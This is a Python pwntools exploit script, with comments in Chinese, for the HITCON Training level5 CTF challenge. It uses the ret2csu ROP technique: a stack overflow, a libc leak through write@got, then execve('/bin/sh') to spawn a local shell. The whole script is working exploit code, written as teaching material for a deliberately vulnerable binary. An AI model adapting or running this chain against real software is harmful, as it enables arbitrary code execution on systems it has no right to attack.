#!/usr/bin/env python3
"""
ret2csu —— 64 位下用 __libc_csu_init 的通用 gadget 调用任意函数（附加题）

题目：HITCON Training level5（CTF-Wiki 中级 ROP 示例）
保护：Partial RELRO / No canary / NX enabled / No PIE
漏洞：vulnerable_function() 中 char buf[128]; read(0, buf, 512);
      read 允许写入 512 字节，溢出 136 字节后可覆盖返回地址。

难点：x86-64 前三个参数走 rdi/rsi/rdx，程序里找不到 pop rdx; ret，
      也没有 system 与 "/bin/sh"。利用 __libc_csu_init 的两段 gadget：

  csu_end   (0x40061a): pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
  csu_front (0x400600): mov rdx, r13; mov rsi, r14; mov edi, r15d;
                        call qword ptr [r12 + rbx*8];
                        add rbx, 1; cmp rbx, rbp; jne csu_front
                        (随后 add rsp,8; pop ...; ret)

取 rbx=0, rbp=1，则 call 只执行一次，随后比较相等、不跳回，
再弹掉 7 个 qword 后返回到 last。

三阶段：
  1) write(1, write@got, 8) 泄漏 write 地址，返回 main
  2) read(0, bss, 16) 写入 [execve 地址]["/bin/sh"]
  3) execve(bss+8, NULL, NULL)
"""

from common import *

OFFSET = 0x80 + 8          # buf[128] + saved rbp
CSU_FRONT = 0x400600
CSU_END = 0x40061A
LIBC = "/lib/x86_64-linux-gnu/libc.so.6"


def csu(rbx, rbp, r12, r13, r14, r15, last):
    """构造一次 __libc_csu_init gadget 调用。"""
    return flat(
        b"A" * OFFSET,
        p64(CSU_END),
        p64(rbx), p64(rbp), p64(r12), p64(r13), p64(r14), p64(r15),
        p64(CSU_FRONT),
        b"B" * 0x38,        # add rsp,8; pop rbx..r15 共 7 个 qword
        p64(last),
    )


def main():
    args = build_parser("ret2csu (level5) exploit").parse_args()
    init("amd64")

    elf = ELF(bin_path("level5"))
    libc = ELF(LIBC, checksec=False)

    write_got = elf.got["write"]
    read_got = elf.got["read"]
    main_addr = elf.symbols["main"]
    bss = elf.bss()

    log.info("write@got = %#x, read@got = %#x, main = %#x, bss = %#x",
             write_got, read_got, main_addr, bss)
    log.info("csu_end = %#x, csu_front = %#x", CSU_END, CSU_FRONT)
    log.info("libc(%s): write=%#x execve=%#x", LIBC,
             libc.symbols["write"], libc.symbols["execve"])

    p = process(bin_path("level5"))
    p.recvuntil(b"Hello, World\n")

    # ---------- 阶段 1：泄漏 write ----------
    # write(1, write_got, 8) -> rdi=1, rsi=write_got, rdx=8
    p.send(csu(0, 1, write_got, 8, write_got, 1, main_addr))
    leak = u64(p.recv(8))
    p.recvuntil(b"Hello, World\n")

    libc_base = leak - libc.symbols["write"]
    execve_addr = libc_base + libc.symbols["execve"]
    log.info("泄漏 write = %#x", leak)
    log.info("libc_base = %#x (页对齐: %s)", libc_base, libc_base & 0xFFF == 0)
    log.info("execve    = %#x", execve_addr)
    check(libc_base & 0xFFF == 0, "libc 基址页对齐，泄漏计算正确")

    # ---------- 阶段 2：把 execve 地址与 /bin/sh 写进 bss ----------
    # read(0, bss, 16) -> rdi=0, rsi=bss, rdx=16
    p.send(csu(0, 1, read_got, 16, bss, 0, main_addr))
    p.send(p64(execve_addr) + b"/bin/sh\x00")
    p.recvuntil(b"Hello, World\n")

    # ---------- 阶段 3：execve("/bin/sh", NULL, NULL) ----------
    # call qword ptr [bss] -> execve; rdi=bss+8, rsi=0, rdx=0
    p.send(csu(0, 1, bss, 0, 0, bss + 8, main_addr))
    return finish(p, args)


if __name__ == "__main__":
    raise SystemExit(0 if main() else 1)
